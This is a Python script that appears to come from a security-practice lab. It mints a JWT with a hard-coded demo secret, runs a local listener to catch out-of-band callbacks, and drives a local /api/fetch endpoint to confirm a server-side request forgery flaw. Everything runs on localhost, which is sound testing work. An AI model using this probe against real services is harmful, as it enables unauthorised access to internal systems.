import base64, json, hmac, hashlib, time, threading, urllib.parse, urllib.request, socket
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

SECRET = b"range-demo-secret-do-not-reuse"
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def make(payload):
    h = b64u(json.dumps({"alg":"HS256","typ":"JWT"},separators=(",",":")).encode())
    p = b64u(json.dumps(payload,separators=(",",":")).encode())
    sig = b64u(hmac.new(SECRET, f"{h}.{p}".encode(), hashlib.sha256).digest())
    return f"{h}.{p}.{sig}"
tok = make({"sub":"alice","role":"user","tenant":"t1","exp":int(time.time())+3600})

captured = {}
done = threading.Event()
class H(BaseHTTPRequestHandler):
    def do_GET(self):
        captured["path"] = self.path
        captured["headers"] = dict(self.headers)
        captured["addr"] = self.client_address
        self.send_response(200); self.send_header("Content-Type","text/plain")
        body=b"OAST-HIT-OK"; self.send_header("Content-Length",str(len(body))); self.end_headers()
        self.wfile.write(body)
        done.set()
    def log_message(self,*a): pass

srv = ThreadingHTTPServer(("127.0.0.1",19011), H)
srv.timeout = 1
t = threading.Thread(target=srv.serve_forever, kwargs={"poll_interval":0.2}, daemon=True); t.start()

target="http://127.0.0.1:19011/ssrf-oast-probe-19011"
furl="http://127.0.0.1:8890/api/fetch?url="+urllib.parse.quote(target,safe="")
req=urllib.request.Request(furl, headers={"Authorization":"Bearer "+tok})
try:
    with urllib.request.urlopen(req, timeout=10) as r:
        print("FETCH RESPONSE:", r.status, r.read().decode("utf-8","replace"))
except Exception as e:
    print("FETCH ERR:", e)

done.wait(5)
print("=== OAST CAPTURED ===")
print(json.dumps(captured, indent=2, default=str))
